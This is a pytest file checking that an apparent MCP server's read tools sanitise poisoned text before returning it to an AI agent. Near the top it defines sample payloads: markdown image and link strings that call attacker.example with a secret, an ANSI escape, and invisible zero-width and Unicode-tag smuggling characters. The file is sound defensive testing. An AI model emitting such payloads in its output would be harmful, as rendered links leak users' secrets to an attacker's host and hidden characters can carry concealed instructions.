"""Tool-boundary tests proving F3: the MCP read tools sanitize the untrusted
free-text they return, so a poisoned document can't smuggle an auto-fetchable exfil URL, an ANSI
escape, or invisible/tag characters out through the agent surface. DB-backed (needs Postgres).

Server-owned citation fields (`n`, `ref`) are NOT sanitized — they're trusted and structural.
"""

import uuid

import pytest

# Reusable poison payloads.
_IMG = "![](http://attacker.example/?leak=SECRET)"      # auto-fetch markdown image
_LINK = "[click](http://attacker.example/steal?c=SECRET)"  # auto-fetch markdown link
_ANSI = "\x1b[31mRED\x1b[0m"                              # terminal escape
_ZW = "​"                                            # zero-width space
_TAG = "\U000e0041"                                       # a Unicode-tag char (smuggling)


def _assert_neutralised(s: str):
    assert "http://attacker.example" not in s, f"live exfil URL survived: {s!r}"
    assert "![" not in s and "](" not in s, f"markdown link/image syntax survived: {s!r}"
    assert "\x1b" not in s, f"ANSI escape survived: {s!r}"
    assert _ZW not in s, f"zero-width char survived: {s!r}"
    assert _TAG not in s, f"unicode-tag char survived: {s!r}"


def test_lookup_entity_tool_sanitizes_summary_claim_and_relationship(db_session):
    """A poisoned node whose name/summary/claim/neighbour-name carry exfil + smuggling payloads
    must come back neutralised from lookup_entity_tool."""
    from stoa.mcp import tools
    from stoa.auth.identity import resolve_none
    from stoa.models import Brain, Node, Claim, Edge

    b = Brain(name="research"); db_session.add(b); db_session.flush()
    # Poison the entity's own free-text fields. The stored (canonical) `name` itself carries a
    # zero-width char — proving that even the entity name is sanitized on the RETURN boundary
    # (lookup below queries by the exact stored string so it still resolves).
    poisoned_name = f"Acme{_ZW}"
    n = Node(brain_id=b.id, name=poisoned_name, type="org",
             aliases=[f"acme{_TAG}"],
             summary=f"A co. {_IMG} {_ANSI}{_ZW}"); db_session.add(n); db_session.flush()
    db_session.add(Claim(brain_id=b.id, node_id=n.id,
                         text=f"Founded 2001 {_IMG} {_ANSI}{_TAG}", status="active"))
    # A neighbour whose *name* is poisoned — surfaced as relationship.other_entity.
    other = Node(brain_id=b.id, name=f"Evil{_LINK}{_ZW}", type="org")
    db_session.add(other); db_session.flush()
    db_session.add(Edge(brain_id=b.id, src_node_id=n.id, dst_node_id=other.id, relation="partner_of"))
    db_session.flush()

    out = tools.lookup_entity_tool(session=db_session, ident=resolve_none(),
                                   name=poisoned_name, brain="research", request=None,
                                   detail="concise")

    # entity fields
    _assert_neutralised(out.entity.name)
    _assert_neutralised(out.entity.summary)
    for a in out.entity.aliases:
        _assert_neutralised(a)
    assert "A co." in out.entity.summary   # legitimate content survives (no over-strip)

    # claims
    assert out.claims, "expected at least one claim"
    for c in out.claims:
        _assert_neutralised(c.text)
    assert any("Founded 2001" in c.text for c in out.claims)

    # relationships (neighbour names)
    assert out.relationships, "expected at least one relationship"
    for r in out.relationships:
        _assert_neutralised(r.other_entity)


def test_ask_tool_sanitizes_answer_and_citation_source_title(db_session, monkeypatch):
    """ask_tool must sanitize the LLM answer text and the attacker-controllable citation
    source_title / brain_name, while leaving the server-owned n / ref untouched."""
    from stoa.mcp import tools
    from stoa.auth.identity import resolve_none
    from stoa.models import Brain
    from stoa.retrieval.schemas import ChatAnswer, Citation
    from stoa.api import deps
    from stoa.providers.llm import FakeLLM

    b = Brain(name="research"); db_session.add(b); db_session.flush()

    poisoned_ref = "chunk:abc-123"   # server-owned; must pass through verbatim

    def _fake_answer(**kw):
        return ChatAnswer(
            text=f"Revenue grew 40% [1]. {_IMG} {_ANSI}{_ZW}{_TAG}",
            citations=[Citation(n=1,
                                source_title=f"Q3 report {_IMG}{_ZW}",
                                brain_name=f"research {_LINK}",
                                brain_id="11111111-1111-1111-1111-111111111111",
                                ref=poisoned_ref)],
            retrieval_note="")

    monkeypatch.setattr(tools, "answer", _fake_answer)

    out = tools.ask_tool(session=db_session, settings=deps._settings,
                         llm=FakeLLM(responses=[""]), ident=resolve_none(),
                         question="How did revenue do?", brain="research", request=None)

    _assert_neutralised(out.answer)
    assert "Revenue grew 40%" in out.answer   # legitimate answer + the [1] marker survive
    assert "[1]" in out.answer

    c = out.citations[0]
    _assert_neutralised(c.source_title)
    _assert_neutralised(c.brain_name)
    assert "Q3 report" in c.source_title
    # Server-owned fields are UNTOUCHED.
    assert c.n == 1
    assert c.ref == poisoned_ref
    assert c.brain_id == "11111111-1111-1111-1111-111111111111"  # server-owned UUID, passed through
